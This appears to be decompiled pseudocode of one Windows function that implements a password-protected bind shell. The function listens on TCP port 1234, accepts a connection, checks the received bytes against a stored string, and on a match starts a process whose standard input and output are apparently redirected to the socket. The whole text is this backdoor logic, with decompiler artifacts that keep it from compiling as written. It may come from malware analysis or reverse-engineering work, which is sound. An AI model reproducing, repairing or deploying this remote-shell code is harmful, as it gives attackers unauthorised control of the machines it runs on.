extern char g_eb2140;
extern char g_eb2144;
extern char g_eb2158;
extern char g_eb2168;
extern char g_eb8e2f;
extern char g_eb8e85;
extern char g_eb8ea1;
extern char g_eb8eb3;
extern char g_eb8ebf;

void VM_1()
{
    int tmp_1192;  // tmp #1192
    unsigned int v0;  // [bp-0x304]
    int tmp_697;  // tmp #697
    void* v1;  // [bp-0x300], Other Possible Types: unsigned int *
    void* v2;  // [bp-0x2f8]
    unsigned int v3;  // [bp-0x2f0]
    char v4;  // [bp-0x274]
    unsigned int *v6;  // eax
    void* v8;  // ebx
    unsigned int *v9;  // eax
    unsigned int *v10;  // esi
    unsigned int v11;  // ebp
    unsigned int v12;  // eax

    WSAStartup(514, &v4);
    v6 = WSASocketA(2, 1, 6, NULL, 0, 0);
    tmp_1192 = *((int *)(8 + g_eb8e85));
    *((short *)(*((int *)(8 + g_eb8e85)) - 224)) = 2;
    htons(1234);
    *((short *)(tmp_1192 - 222)) = *((int *)g_eb8ebf);
    htonl(0);
    v2 = 0;
    *((int *)(g_eb8ea1 + -220)) = g_eb8e2f;
    v8 = v2;
    bind(v6, g_eb8ea1 - 224, 16);
    v1 = v6;
    listen(v1, 1);
    v9 = accept(v1, *((int *)(8 + g_eb8e85)) - 224, v8);
    v10 = v9;
    v11 = *((int *)(8 + g_eb8e85));
    memset(*((int *)(8 + g_eb8e85)) - 208, v8, 0xc8);
    recv(v10, v11 - 208, 200, v8);
    v12 = strcmp(v11 - 208, &g_eb2140);
    v3 = v12;
    v1 = v8;
    v0 = v11;
    g_eb8eb3 = v10;
    g_eb8ea1 = v0;
    if (!(((char)[D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-752, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 2) & 64))
    {
        send(g_eb8eb3, &g_eb2144, 16, v1);
        closesocket(*((int *)g_eb8ebf));
    }
    else
    {
        send(g_eb8eb3, &g_eb2158, 13, v1);
        tmp_697 = *((int *)(12 + g_eb8e85));
        *((int *)(g_eb8ea1 + -696)) = 68;
        *((short *)(g_eb8ea1 - 648)) = 0;
        *((int *)(g_eb8ea1 - 632)) = 2;
        *((int *)(g_eb8ea1 - 636)) = 2;
        *((int *)(g_eb8ea1 - 640)) = 2;
        *((int *)(g_eb8ea1 - 652)) = 257;
        *((int *)(g_eb8ea1 - 684)) = tmp_697;
        *((int *)(g_eb8ea1 - 688)) = tmp_697;
        *((int *)(g_eb8ea1 - 644)) = tmp_697;
        CreateProcessA(tmp_697, &g_eb2168, tmp_697, tmp_697, 1, tmp_697, tmp_697, tmp_697, g_eb8ea1 - 696, g_eb8ea1 - 712);
    }
    return;
}
